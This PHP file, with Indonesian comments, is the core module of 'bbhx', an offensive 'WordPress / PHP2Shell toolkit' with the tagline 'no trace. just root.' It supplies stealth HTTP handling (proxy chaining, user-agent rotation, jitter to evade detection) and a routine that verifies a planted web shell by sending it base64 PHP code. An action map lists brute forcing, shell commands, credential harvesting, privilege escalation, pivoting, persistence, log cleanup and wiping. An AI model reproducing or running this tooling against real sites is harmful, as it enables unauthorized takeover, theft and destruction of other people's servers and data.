<?php
/**
 * bbhx — core
 * helpers, output berwarna, class Http, state/verify, page helper
 *
 * Pecahan dari bbhx.php (monolith). Di-require oleh bbhx.php.
 */

// ------------------------------------------------------------------ helpers
function has($hay, $needle) {
    return $hay !== null && $hay !== false && strpos((string) $hay, (string) $needle) !== false;
}
function starts_with($s, $p) {
    return strncmp((string) $s, (string) $p, strlen((string) $p)) === 0;
}
/** list option: "a,b,c" atau "@file.txt" */
function arr($v) {
    $v = trim((string) $v);
    if ($v === '') return [];
    if (starts_with($v, '@')) {
        $f = substr($v, 1);
        if (!is_file($f)) { fwrite(STDERR, "file tidak ditemukan: $f\n"); exit(1); }
        $lines = file($f, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES);
        $out = [];
        foreach ($lines as $l) { $l = trim($l); if ($l !== '' && $l[0] !== '#') $out[] = $l; }
        return $out;
    }
    $out = [];
    foreach (explode(',', $v) as $x) { $x = trim($x); if ($x !== '') $out[] = $x; }
    return $out;
}
function record($k, $v) { global $G; $G['data'][$k] = $v; }

// ------------------------------------------------------------------ output (tema: blood & neon)
/**
 * Warna tema "blood & neon" (256-color).
 * r=merah darah, R=crimson gelap, g=hijau toxic, y=belerang, c=cyan neon, w=tulang,
 * br=abu, B=putih bold, blood=merah gelap, eye=merah menyala, toxic=hijau menyala, bone=tulang terang, ash=debu.
 */
function col($s, $c) {
    global $G;
    if (!$G['color']) return (string) $s;
    static $map = [
        'r' => '1;38;5;196', 'R' => '1;38;5;160', 'g' => '1;38;5;46', 'y' => '1;38;5;214',
        'b' => '38;5;33', 'm' => '38;5;201', 'c' => '1;38;5;51', 'w' => '38;5;231',
        'br' => '38;5;240', 'B' => '1;97',
        'blood' => '1;38;5;88', 'eye' => '1;38;5;196', 'toxic' => '1;38;5;82',
        'bone' => '38;5;255', 'ash' => '38;5;243',
    ];
    $code = $map[$c] ?? '0';
    return "\033[" . $code . 'm' . $s . "\033[0m";
}
function say($tag, $msg, $c = 'w') { global $G; if ($G['json']) return; fwrite(STDOUT, $tag . ' ' . col($msg, $c) . PHP_EOL); }
function ok($m) {
    global $G;
    if (!empty($G['selftest_active'])) $G['selftest']['checks'][] = ['ok' => true, 'msg' => (string) $m];
    say(col('  [+]', 'g'), $m, 'toxic');
}
function info($m) { say(col('  [*]', 'c'), $m, 'bone'); }
function warn($m) { say(col('  [!]', 'y'), $m, 'y'); }
function bad($m) {
    global $G;
    $G['last_bad'] = (string) $m;
    if (!empty($G['selftest_active'])) $G['selftest']['checks'][] = ['ok' => false, 'msg' => (string) $m];
    say(col('  [-]', 'r'), $m, 'r');
}
function dim($m)  { say(col('    ·', 'ash'), $m, 'br'); }
function dbg($m)  { global $G; if ($G['debug']) fwrite(STDERR, col('[dbg] ' . $m, 'br') . PHP_EOL); }

/** header seksi: "▓▒░ TITLE ░▒▓ ────────" (string, tanpa newline). */
function head_text($m) {
    $t = (string) $m;
    $plain = '  ▓▒░ ' . $t . ' ░▒▓ ';
    $pad = max(4, 76 - strlen($plain));
    return col('  ▓▒░ ', 'R') . col($t, 'r') . col(' ░▒▓ ', 'R') . col(str_repeat('─', $pad), 'blood');
}
function head($m) {
    global $G;
    if ($G['json']) return;
    fwrite(STDOUT, PHP_EOL . head_text($m) . PHP_EOL);
}

/** logo BBHX (ANSI Shadow, tanpa warna). */
function bbhx_logo_lines() {
    return [
        '██████╗ ██████╗ ██╗  ██╗██╗  ██╗',
        '██╔══██╗██╔══██╗██║  ██║╚██╗██╔╝',
        '██████╔╝██████╔╝███████║ ╚███╔╝ ',
        '██╔══██╗██╔══██╗██╔══██║ ██╔██╗ ',
        '██████╔╝██████╔╝██║  ██║██╔╝ ██╗',
        '╚═════╝ ╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═╝',
    ];
}

/** tengkorak ASCII (segmen [warna, teks]) — mata merah menyala. */
function bbhx_skull_lines() {
    return [
        [['R', '        ▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄']],
        [['R', '      ▄██████████████████████████████████▄']],
        [['R', '     ██████████████████████████████████████']],
        [['R', '     ██████  '], ['blood', '▄▄▄▄▄'], ['R', '  ██████  '], ['blood', '▄▄▄▄▄'], ['R', '  ██████']],
        [['R', '     ██████  '], ['eye', '█████'], ['R', '  ██████  '], ['eye', '█████'], ['R', '  ██████']],
        [['R', '     ██████  '], ['blood', '▀▀▀▀▀'], ['R', '  ██████  '], ['blood', '▀▀▀▀▀'], ['R', '  ██████']],
        [['R', '      ████████████████▄▄▄▄████████████████']],
        [['R', '       ██████████████████████████████████']],
        [['R', '        ████▀█▀█▀█▀████▀█▀█▀█▀████████']],
        [['R', '         ▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀']],
    ];
}

/** banner pembuka. $skull=true buat usage/help (tengkorak + logo), false buat startup (logo doang). */
function bbhx_banner($skull = false) {
    global $G;
    if ($G['json']) return '';
    $o = PHP_EOL;
    if ($skull) {
        foreach (bbhx_skull_lines() as $segs) {
            $o .= '  ';
            foreach ($segs as $s) $o .= col($s[1], $s[0]);
            $o .= PHP_EOL;
        }
        $o .= PHP_EOL;
    }
    foreach (bbhx_logo_lines() as $i => $l) {
        $o .= '          ' . col($l, $i === 5 ? 'blood' : 'r') . PHP_EOL;
    }
    $o .= '          ' . col('▓▒░ ', 'R') . col('W O R D P R E S S  /  P H P 2 S H E L L  T O O L K I T', 'toxic') . col(' ░▒▓', 'R') . PHP_EOL;
    $o .= '          ' . col('v' . BBHX_VERSION . ' ', 'y') . col('// no trace. just root.', 'br') . PHP_EOL . PHP_EOL;
    return $o;
}

/** kotak alert dobel (string). */
function bbhx_box_text($title, array $rows = [], $c = 'g') {
    $inner = 76;
    $fit = function ($txt) use ($inner) {
        $txt = (string) $txt;
        if (strlen($txt) > $inner - 2) $txt = substr($txt, 0, $inner - 6) . '...';
        return $txt . str_repeat(' ', max(0, $inner - 2 - strlen($txt)));
    };
    $out = PHP_EOL . col('  ╔' . str_repeat('═', $inner) . '╗', $c) . PHP_EOL;
    $tp = '>> ' . strtoupper((string) $title);
    $out .= col('  ║ ', $c) . col($fit($tp), 'toxic') . col(' ║', $c) . PHP_EOL;
    $out .= col('  ╟' . str_repeat('─', $inner) . '╢', $c) . PHP_EOL;
    foreach ($rows as $k => $v) {
        $txt = is_int($k) ? (string) $v : sprintf('%-8s : %s', $k, $v);
        $out .= col('  ║ ', $c) . col($fit($txt), 'bone') . col(' ║', $c) . PHP_EOL;
    }
    $out .= col('  ╚' . str_repeat('═', $inner) . '╝', $c) . PHP_EOL;
    return $out;
}
/** kotak alert dobel: bbhx_box('ACCESS GRANTED', ['shell' => $url, ...], 'g'|'r'). */
function bbhx_box($title, array $rows = [], $c = 'g') {
    global $G;
    if ($G['json']) return;
    fwrite(STDOUT, bbhx_box_text($title, $rows, $c));
}

// ------------------------------------------------------------------ stealth & proxy (--proxy, --stealth, --delay, --jitter, --rate, --rotate-ua)
/** pool User-Agent realistis buat rotasi (--rotate-ua / --stealth). */
function bbhx_ua_pool() {
    return [
        'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36',
        'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36 Edg/125.0.0.0',
        'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:127.0) Gecko/20100101 Firefox/127.0',
        'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36',
        'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Safari/605.1.15',
        'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36',
        'Mozilla/5.0 (X11; Linux x86_64; rv:127.0) Gecko/20100101 Firefox/127.0',
    ];
}

/** header browser-like tambahan (--stealth). */
function bbhx_stealth_headers() {
    return [
        'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
        'Accept-Language: en-US,en;q=0.9',
        'Upgrade-Insecure-Requests: 1',
    ];
}

/** normalisasi --proxy: 'host:port' -> 'http://host:port'; dukung http/https/socks4/socks4a/socks5/socks5h; null kalau invalid. */
function bbhx_proxy_norm($proxy) {
    $proxy = trim((string) $proxy);
    if ($proxy === '') return null;
    if (!preg_match('#^[a-z][a-z0-9+.-]*://#i', $proxy)) $proxy = 'http://' . $proxy;
    $p = @parse_url($proxy);
    if (!is_array($p) || empty($p['host']) || empty($p['port'])) return null;
    $scheme = strtolower($p['scheme'] ?? '');
    if (!in_array($scheme, ['http', 'https', 'socks4', 'socks4a', 'socks5', 'socks5h'], true)) return null;
    $port = (int) $p['port'];
    if ($port < 1 || $port > 65535) return null;
    return $proxy;
}

/** pasang proxy ke handle curl (dipakai Http::request + probe target mod-pe). */
function bbhx_curl_proxy($ch, $proxy) {
    $norm = bbhx_proxy_norm($proxy);
    if ($norm === null) return false;
    $p = parse_url($norm);
    $scheme = strtolower($p['scheme']);
    $types = [
        'http' => CURLPROXY_HTTP,
        'https' => defined('CURLPROXY_HTTPS') ? CURLPROXY_HTTPS : CURLPROXY_HTTP,
        'socks4' => CURLPROXY_SOCKS4,
        'socks4a' => CURLPROXY_SOCKS4A,
        'socks5' => CURLPROXY_SOCKS5,
        'socks5h' => defined('CURLPROXY_SOCKS5_HOSTNAME') ? CURLPROXY_SOCKS5_HOSTNAME : CURLPROXY_SOCKS5,
    ];
    curl_setopt($ch, CURLOPT_PROXY, $norm);
    curl_setopt($ch, CURLOPT_NOPROXY, ''); // user minta --proxy eksplisit: jangan biarkan env NO_PROXY (mis. 127.0.0.1) membypass proxy
    if (isset($types[$scheme])) curl_setopt($ch, CURLOPT_PROXYTYPE, $types[$scheme]);
    if (isset($p['user']) && $p['user'] !== '') {
        curl_setopt($ch, CURLOPT_PROXYUSERPWD, urldecode($p['user']) . ':' . urldecode($p['pass'] ?? ''));
    }
    return true;
}

/** opsi CLI -> konfigurasi Http ($G['http']): proxy + delay/jitter/rate + rotasi UA + header browser. */
function bbhx_stealth_cfg(array $opts) {
    $preset = !empty($opts['stealth']);
    $cfg = [
        'proxy' => (!empty($opts['proxy']) ? bbhx_proxy_norm($opts['proxy']) : null),
        'delay_ms' => $preset ? 60 : 0,
        'jitter_ms' => $preset ? 300 : 0,
        'rate' => 0,
        'rotate_ua' => $preset,
        'headers' => $preset,
        'ua' => (string) ($opts['ua'] ?? ''),
    ];
    if (isset($opts['delay']) && $opts['delay'] !== null) $cfg['delay_ms'] = max(0, (int) $opts['delay']);
    if (isset($opts['jitter']) && $opts['jitter'] !== null) $cfg['jitter_ms'] = max(0, (int) $opts['jitter']);
    if (isset($opts['rate']) && $opts['rate'] !== null) $cfg['rate'] = max(0, (int) $opts['rate']);
    if (!empty($opts['rotate_ua'])) $cfg['rotate_ua'] = true;
    return $cfg;
}

/** hitung jeda (ms) sebelum request berikutnya: delay + jitter*rand + rate limit (min interval 1000/rate ms). */
function bbhx_stealth_wait_ms(array $cfg, $rand01 = null, $last_ago_ms = null) {
    $delay = max(0, (int) ($cfg['delay_ms'] ?? 0));
    $jitter = max(0, (int) ($cfg['jitter_ms'] ?? 0));
    $rate = max(0, (int) ($cfg['rate'] ?? 0));
    if ($rand01 === null) $rand01 = mt_rand() / mt_getrandmax();
    $r = max(0.0, min(1.0, (float) $rand01));
    $wait = $delay + (int) round($jitter * $r);
    if ($rate > 0) {
        $min = 1000.0 / $rate;
        if ($last_ago_ms !== null && $last_ago_ms < $min) {
            $wait = max($wait, (int) ceil($min - $last_ago_ms));
        }
    }
    return (int) $wait;
}

/** proxy buat ditampilin (password disamarkan). */
function bbhx_stealth_mask_proxy($proxy) {
    $proxy = (string) $proxy;
    if ($proxy === '') return null;
    if (preg_match('#^([a-z0-9]+://)([^/@:]+):([^/@]*)@(.+)$#i', $proxy, $m)) {
        return $m[1] . $m[2] . ':***@' . $m[4];
    }
    return $proxy;
}

/** ringkasan satu baris konfigurasi stealth ("" kalau gak ada yang aktif). */
function bbhx_http_summary(array $cfg) {
    $p = [];
    if (!empty($cfg['proxy'])) $p[] = 'proxy ' . bbhx_stealth_mask_proxy($cfg['proxy']);
    if (!empty($cfg['delay_ms'])) $p[] = 'delay ' . (int) $cfg['delay_ms'] . 'ms';
    if (!empty($cfg['jitter_ms'])) $p[] = 'jitter ' . (int) $cfg['jitter_ms'] . 'ms';
    if (!empty($cfg['rate'])) $p[] = 'rate ' . (int) $cfg['rate'] . '/s';
    if (!empty($cfg['rotate_ua'])) $p[] = 'rotate-ua';
    if (!empty($cfg['headers'])) $p[] = 'browser-headers';
    return implode(' · ', $p);
}

/** bagian "http" buat JSON (seragam di semua action). */
function bbhx_http_json(array $cfg) {
    return [
        'proxy' => !empty($cfg['proxy']) ? bbhx_stealth_mask_proxy($cfg['proxy']) : null,
        'delay_ms' => (int) ($cfg['delay_ms'] ?? 0),
        'jitter_ms' => (int) ($cfg['jitter_ms'] ?? 0),
        'rate' => (int) ($cfg['rate'] ?? 0),
        'rotate_ua' => !empty($cfg['rotate_ua']),
        'headers' => !empty($cfg['headers']),
    ];
}

// ------------------------------------------------------------------ JSON seragam (semua action)
/** key data yang nentuin sukses per action (null = action read-only, sukses kalau gak fatal). */
function bbhx_json_action_key($action) {
    static $map = [
        'scan' => null, 'vuln' => 'vuln_hits', 'enum' => 'plugins', 'brute' => 'brute_hits',
        'shell' => 'shell', 'cmd' => 'cmd', 'panel' => 'panel', 'info' => 'shell_info',
        'ls' => 'ls', 'pull' => 'pull', 'push' => 'push', 'sql' => 'sql', 'dump' => 'dump',
        'wpadmin' => 'wpadmin', 'wpusers' => 'wpusers', 'wpuserdel' => 'wpuserdel',
        'wpplugins' => 'wpplugins', 'wpplugin' => 'wpplugin', 'wpthemes' => 'wpthemes',
        'wpposts' => 'wpposts', 'wppost' => 'wppost', 'wpconfig' => 'wpconfig', 'wpcli' => 'wpcli',
        'harvest' => 'harvest', 'privesc' => 'privesc', 'pivot' => 'pivot', 'persist' => 'persist',
        'cleanup' => 'cleanup', 'wipe' => 'wipe',
        'upgrade' => 'upgrade', 'ics' => 'ics_inject', 'hfe' => 'hfe', 'stack' => 'stack',
        'php2shell' => 'php2shell', 'auto' => 'auto', 'exploit' => 'auto', 'selftest' => 'selftest',
    ];
    return array_key_exists($action, $map) ? $map[$action] : null;
}

/** tentuin ok=true/false dari data yang sudah di-record (+ flag fail dari catch/validasi). */
function bbhx_json_is_ok($action, array $data, $lastBad = null) {
    global $G;
    if (!empty($G['json_ctx']['fail'])) return false;
    // target gak bisa dihubungi (HTTP code 0): scan/vuln/enum/stack dianggap gagal walau struktur data terbentuk
    if (in_array($action, ['scan', 'vuln', 'enum', 'stack'], true)
        && array_key_exists('home_code', $data) && (int) $data['home_code'] === 0) return false;
    $key = bbhx_json_action_key($action);
    if ($key === null) return true;
    if (array_key_exists($key, $data)) {
        $v = $data[$key];
        if ($v === null) return false;
        if (is_array($v) && array_key_exists('ok', $v) && (bool) $v['ok']) return true;
        // fallback cross-lane: php2shell gagal tapi wp auto (record `auto`) sukses
        if ($action === 'php2shell' && isset($data['auto']) && is_array($data['auto']) && !empty($data['auto']['ok'])) return true;
        if ($action === 'auto' || $action === 'exploit') {
            if (!is_array($v)) return false;
            if (!empty($v['dry_run'])) return true;
            if (!empty($v['shell'])) return true;
            if (isset($v['ics_inject']['status']) && $v['ics_inject']['status'] === 'ok') return true;
            if (isset($v['fallback']) && is_array($v['fallback']) && !empty($v['fallback']['ok'])) return true;
            return false;
        }
        if (is_array($v) && array_key_exists('ok', $v)) return false;
        if ($action === 'brute') return !empty($v);
        return true;
    }
    // key belum sempat di-record (mis. cmd tanpa --cmd, ics patched): gagal kalau ada bad() terakhir
    return $lastBad === null;
}

/** tandai JSON gagal (dipakai catch fatal / validasi awal); exit tetap di caller. */
function bbhx_json_fail($msg) {
    global $G;
    if (!isset($G['json_ctx']) || !is_array($G['json_ctx'])) $G['json_ctx'] = [];
    $G['json_ctx']['fail'] = true;
    $G['json_ctx']['error'] = (string) $msg;
}

/** susun dokumen JSON final: field seragam (tool, ok, action, lane, target, error, elapsed_ms, http) + data action. */
function bbhx_json_finalize() {
    global $G;
    $ctx = (isset($G['json_ctx']) && is_array($G['json_ctx'])) ? $G['json_ctx'] : [];
    $data = (isset($G['data']) && is_array($G['data'])) ? $G['data'] : [];
    $action = (string) ($ctx['action'] ?? '');
    $lastBad = $G['last_bad'] ?? null;
    $ok = bbhx_json_is_ok($action, $data, $lastBad);
    $err = $ctx['error'] ?? null;
    if ($ok) {
        $err = null;
    } elseif ($err === null) {
        $key = bbhx_json_action_key($action);
        if ($key !== null && isset($data[$key]) && is_array($data[$key]) && !empty($data[$key]['error'])) {
            $err = (string) $data[$key]['error'];
        } elseif ($lastBad !== null) {
            $err = (string) $lastBad;
        } elseif (isset($data['home_code']) && (int) $data['home_code'] === 0) {
            $le = (string) ($G['http_last_error'] ?? '');
            $err = 'target tidak bisa dihubungi' . ($le !== '' ? ': ' . $le : ' (HTTP code 0)');
        }
    }
    $http = (isset($G['http']) && is_array($G['http'])) ? $G['http'] : [];
    $out = [
        'tool' => $data['tool'] ?? ['name' => 'bbhx', 'version' => BBHX_VERSION],
        'ok' => $ok,
        'action' => $action,
        'lane' => $ctx['lane'] ?? null,
        'target' => $data['target'] ?? ($ctx['target'] ?? null),
        'error' => $err,
        'elapsed_ms' => isset($G['t_start']) ? (int) round((microtime(true) - $G['t_start']) * 1000) : 0,
        'http' => bbhx_http_json($http),
    ];
    foreach ($data as $k => $v) {
        if (!array_key_exists($k, $out)) $out[$k] = $v;
    }
    return $out;
}

/** cetak JSON sekali (idempotent; dipanggil di akhir main + register_shutdown_function buat exit() awal). */
function bbhx_json_emit() {
    global $G;
    if (empty($G['json']) || !empty($G['json_emitted'])) return;
    $G['json_emitted'] = true;
    fwrite(STDOUT, json_encode(bbhx_json_finalize(), JSON_PRETTY_PRINT | JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE) . PHP_EOL);
}

// ------------------------------------------------------------------ HTTP
class Http {
    public $base;
    public $cookieFile;
    public $ua;
    public $timeout;
    public $proxy = null;
    public $delay_ms = 0;
    public $jitter_ms = 0;
    public $rate = 0;
    public $rotate_ua = false;
    public $ua_pool = [];
    public $extra_headers = [];
    private $last_req_at = 0.0;

    public function __construct($base, $timeout = 20, $ua = '') {
        global $G;
        $this->base = rtrim($base, '/');
        $this->timeout = max(5, (int) $timeout);
        $cfg = (isset($G['http']) && is_array($G['http'])) ? $G['http'] : [];
        $this->proxy = !empty($cfg['proxy']) ? (string) $cfg['proxy'] : null;
        $this->delay_ms = max(0, (int) ($cfg['delay_ms'] ?? 0));
        $this->jitter_ms = max(0, (int) ($cfg['jitter_ms'] ?? 0));
        $this->rate = max(0, (int) ($cfg['rate'] ?? 0));
        $this->rotate_ua = !empty($cfg['rotate_ua']);
        $this->ua_pool = bbhx_ua_pool();
        $this->extra_headers = !empty($cfg['headers']) ? bbhx_stealth_headers() : [];
        $fixed = $ua !== '' ? $ua : (string) ($cfg['ua'] ?? '');
        if ($fixed !== '') {
            $this->ua = $fixed;
            $this->rotate_ua = false; // --ua eksplisit menang atas rotasi
        } elseif ($this->rotate_ua) {
            $this->ua = $this->pick_ua();
        } else {
            $this->ua = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36';
        }
        $this->cookieFile = sys_get_temp_dir() . DIRECTORY_SEPARATOR . 'bbhx_' . md5($this->base) . '.jar';
        @unlink($this->cookieFile);
    }

    /** UA buat request berikutnya (acak dari pool kalau --rotate-ua / --stealth). */
    public function pick_ua() {
        if ($this->rotate_ua && $this->ua_pool) return $this->ua_pool[array_rand($this->ua_pool)];
        return $this->ua;
    }

    /** jeda antar request: delay + jitter + rate limit (min interval). */
    public function throttle() {
        $ago = $this->last_req_at > 0 ? (microtime(true) - $this->last_req_at) * 1000 : null;
        $wait = bbhx_stealth_wait_ms([
            'delay_ms' => $this->delay_ms, 'jitter_ms' => $this->jitter_ms, 'rate' => $this->rate,
        ], mt_rand() / mt_getrandmax(), $ago);
        if ($wait > 0) usleep($wait * 1000);
        $this->last_req_at = microtime(true);
    }

    /** pasang proxy (+ UA + header stealth) ke handle curl; $headers = header request user (digabung, bukan ditimpa). */
    public function apply_curl($ch, $headers = null) {
        if ($this->proxy !== null && $this->proxy !== '') bbhx_curl_proxy($ch, $this->proxy);
        if ($headers !== null) {
            $req = is_array($headers) ? $headers : [];
            if ($this->extra_headers) {
                $have = [];
                foreach ($req as $hh) $have[strtolower(trim(explode(':', (string) $hh, 2)[0]))] = true;
                foreach ($this->extra_headers as $eh) {
                    $nm = strtolower(trim(explode(':', $eh, 2)[0]));
                    if (!isset($have[$nm])) { $req[] = $eh; $have[$nm] = true; }
                }
            }
            curl_setopt($ch, CURLOPT_HTTPHEADER, array_values(array_filter($req)));
        }
    }

    public function u($path) { return $this->base . '/' . ltrim((string) $path, '/'); }

    /** URL relatif (mis. hasil elFinder "/wp-content/plugins/.../lib/php/../files/x.php") -> absolut + rapikan ".." */
    public function abs($url) {
        $url = (string) $url;
        if ($url === '') return '';
        if (preg_match('#^https?://#i', $url)) return preg_replace('#/[^/]+/\.\./#', '/', $url);
        $url = preg_replace('#/[^/]+/\.\./#', '/', $url);
        if ($url[0] === '/') {
            $p = parse_url($this->base);
            $origin = ($p['scheme'] ?? 'http') . '://' . ($p['host'] ?? '') . (isset($p['port']) ? ':' . $p['port'] : '');
            return $origin . $url;
        }
        return $this->base . '/' . ltrim($url, '/');
    }

    public function reset_cookies() { @unlink($this->cookieFile); }

    public function has_cookie($needle) {
        if (!is_file($this->cookieFile)) return false;
        foreach (file($this->cookieFile, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES) as $line) {
            if ($line === '') continue;
            if ($line[0] === '#') {
                if (starts_with($line, '#HttpOnly_')) $line = substr($line, 1);
                else continue;
            }
            $parts = explode("\t", $line);
            if (count($parts) >= 7 && has($parts[5], $needle)) return true;
        }
        return false;
    }

    public function request($url, $post = null, $files = null, $headers = []) {
        global $G;
        $this->throttle();
        $ch = curl_init();
        $hdrs = [];
        curl_setopt($ch, CURLOPT_HEADERFUNCTION, function ($ch, $h) use (&$hdrs) {
            $p = explode(':', $h, 2);
            if (count($p) === 2) $hdrs[strtolower(trim($p[0]))] = trim($p[1]);
            return strlen($h);
        });
        curl_setopt_array($ch, [
            CURLOPT_URL            => $url,
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_FOLLOWLOCATION => true,
            CURLOPT_MAXREDIRS      => 10,
            CURLOPT_TIMEOUT        => $this->timeout,
            CURLOPT_CONNECTTIMEOUT => min(10, $this->timeout),
            CURLOPT_USERAGENT      => $this->pick_ua(),
            CURLOPT_COOKIEJAR      => $this->cookieFile,
            CURLOPT_COOKIEFILE     => $this->cookieFile,
            CURLOPT_ENCODING       => '',
            CURLOPT_SSL_VERIFYPEER => false,
            CURLOPT_SSL_VERIFYHOST => 0,
        ]);
        $this->apply_curl($ch, $headers);
        if ($post !== null) {
            curl_setopt($ch, CURLOPT_POST, true);
            curl_setopt($ch, CURLOPT_POSTFIELDS, $post);
        }
        if ($files !== null) {
            curl_setopt($ch, CURLOPT_POST, true);
            curl_setopt($ch, CURLOPT_POSTFIELDS, $files);
        }
        $t0     = microtime(true);
        $resp   = curl_exec($ch);
        $t1     = microtime(true);
        $code   = (int) curl_getinfo($ch, CURLINFO_RESPONSE_CODE);
        $effUrl = (string) curl_getinfo($ch, CURLINFO_EFFECTIVE_URL);
        $err    = curl_error($ch);
        curl_close($ch);
        if ($resp === false) {
            $G['http_last_error'] = $err;
            dbg("curl error: $err ($url)");
            return ['code' => 0, 'body' => '', 'headers' => $hdrs, 'url' => $effUrl ?: $url, 'error' => $err, 't0' => $t0, 't1' => $t1, 'time' => $t1 - $t0];
        }
        return ['code' => $code, 'body' => $resp, 'headers' => $hdrs, 'url' => $effUrl ?: $url, 'error' => null, 't0' => $t0, 't1' => $t1, 'time' => $t1 - $t0];
    }
}


// ------------------------------------------------------------------ state & verify
function state_file($base) { return sys_get_temp_dir() . DIRECTORY_SEPARATOR . 'bbhx_state_' . md5($base) . '.json'; }
function load_state($base) {
    $f = state_file($base);
    if (!is_file($f)) return [];
    $j = json_decode((string) file_get_contents($f), true);
    return is_array($j) ? $j : [];
}
function save_state($base, array $s) {
    file_put_contents(state_file($base), json_encode($s, JSON_PRETTY_PRINT));
}

/**
 * Probe verify shell v4: aksi `php` + marker acak yang GAK muncul di request (base64 doang).
 * Halaman 404/soft-404 yang cuma mantulin URL/query (`?bbhx=echo BBHX_OK`) gak bisa lolos.
 * Return ['url' => <url aksi php>, 'token' => <marker yang harus muncul di body>].
 */
function verify_shell_probe(Http $h, $url) {
    $tok = 'BBHX_OK_' . bin2hex(random_bytes(5));
    $code = 'echo ' . var_export($tok, true) . ';';
    return [
        'url'   => shell_url_action($url, 'php', ['c' => base64_encode($code)]),
        'token' => $tok,
    ];
}

/** Body balasan verify shell lama (v1/v2/v3, raw `echo BBHX_OK`): wajib output polos, bukan halaman HTML yang mantulin query. */
function verify_shell_body_ok($body) {
    $b = trim((string) $body);
    if ($b === 'BBHX_OK') return true;
    return strpos($b, 'BBHX_OK') === 0 && strlen($b) < 200 && !has($b, '<') && stripos($b, 'bbhx=') === false;
}

function verify_shell(Http $h, $url) {
    if (!$url) return false;
    // 1) shell v4: aksi php + token acak (token gak ada di URL -> aman dari 404 page yang mantulin query)
    $p = verify_shell_probe($h, $url);
    $r = $h->request($p['url']);
    if ($r['code'] === 200 && has($r['body'], $p['token'])) return true;
    // 2) fallback shell lama: raw echo BBHX_OK, body wajib polos
    $r2 = $h->request($url . (has($url, '?') ? '&' : '?') . 'bbhx=' . urlencode('echo BBHX_OK'));
    return $r2['code'] === 200 && verify_shell_body_ok($r2['body']);
}

function get_rest_nonce(Http $h) {
    $r = $h->request($h->u('/wp-admin/'));
    if ($r['code'] === 200 && preg_match('/"nonce"\s*:\s*"([a-f0-9]+)"/', $r['body'], $m)) return $m[1];
    $r2 = $h->request($h->u('/wp-admin/admin-ajax.php?action=rest-nonce'));
    if ($r2['code'] === 200 && preg_match('/^[a-f0-9]{4,}$/', trim($r2['body']))) return trim($r2['body']);
    return null;
}


function bbhx_fetch_page(Http $h, $url) {
    static $cache = [];
    $key = (string) $url;
    if (!array_key_exists($key, $cache)) $cache[$key] = $h->request($key);
    return $cache[$key];
}

/** daftar URL halaman yg mungkin memuat form Elementor (home, REST pages/posts, link homepage, sitemap) */
function bbhx_page_urls(Http $h, $max = 40) {
    $urls = [];
    $add = function ($u) use (&$urls, $h, $max) {
        if (count($urls) >= $max) return;
        $u = html_entity_decode(trim((string) $u), ENT_QUOTES, 'UTF-8');
        if ($u === '') return;
        if (starts_with($u, '/')) $u = $h->abs($u);
        if (!preg_match('#^https?://#i', $u)) return;
        $hp = parse_url($h->base); $up = parse_url($u);
        if (strcasecmp($hp['host'] ?? '', $up['host'] ?? '') !== 0) return;
        if (preg_match('#/(wp-admin|wp-content|wp-includes|wp-json|wp-login\.php|xmlrpc\.php|feed)(/|$|\?)#i', $u)) return;
        $urls[$u] = true;
    };
    $add($h->base . '/');
    foreach (['pages' => 30, 'posts' => 10] as $type => $n) {
        foreach (['/?rest_route=/wp/v2/' . $type, '/wp-json/wp/v2/' . $type] as $ep) {
            $sep = has($ep, '?') ? '&' : '?';
            $r = $h->request($h->u($ep . $sep . 'per_page=' . $n . '&_fields=id,link'));
            if ($r['code'] !== 200) continue;
            $j = json_decode($r['body'], true);
            if (!is_array($j)) continue;
            foreach ($j as $p) { if (!empty($p['link'])) $add($p['link']); }
            break; // endpoint ini jalan
        }
    }
    if (count($urls) <= 1) {
        // REST mati/diblok -> fallback: link internal di homepage + sitemap
        $home = bbhx_fetch_page($h, $h->base . '/');
        if (preg_match_all('/href=["\']([^"\']+)["\']/i', $home['body'], $m)) {
            foreach ($m[1] as $u) $add($u);
        }
        foreach (['/wp-sitemap.xml', '/sitemap.xml', '/sitemap_index.xml'] as $sm) {
            $r = $h->request($h->u($sm));
            if ($r['code'] === 200 && has($r['body'], '<loc>')) {
                if (preg_match_all('#<loc>\s*([^<\s]+)\s*</loc>#i', $r['body'], $m)) {
                    foreach ($m[1] as $u) $add($u);
                }
                break;
            }
        }
    }
    return array_keys($urls);
}

/** kirim submit form Elementor; $files = ['form_fields[file][1]' => CURLFile|CURLStringFile, ...] */

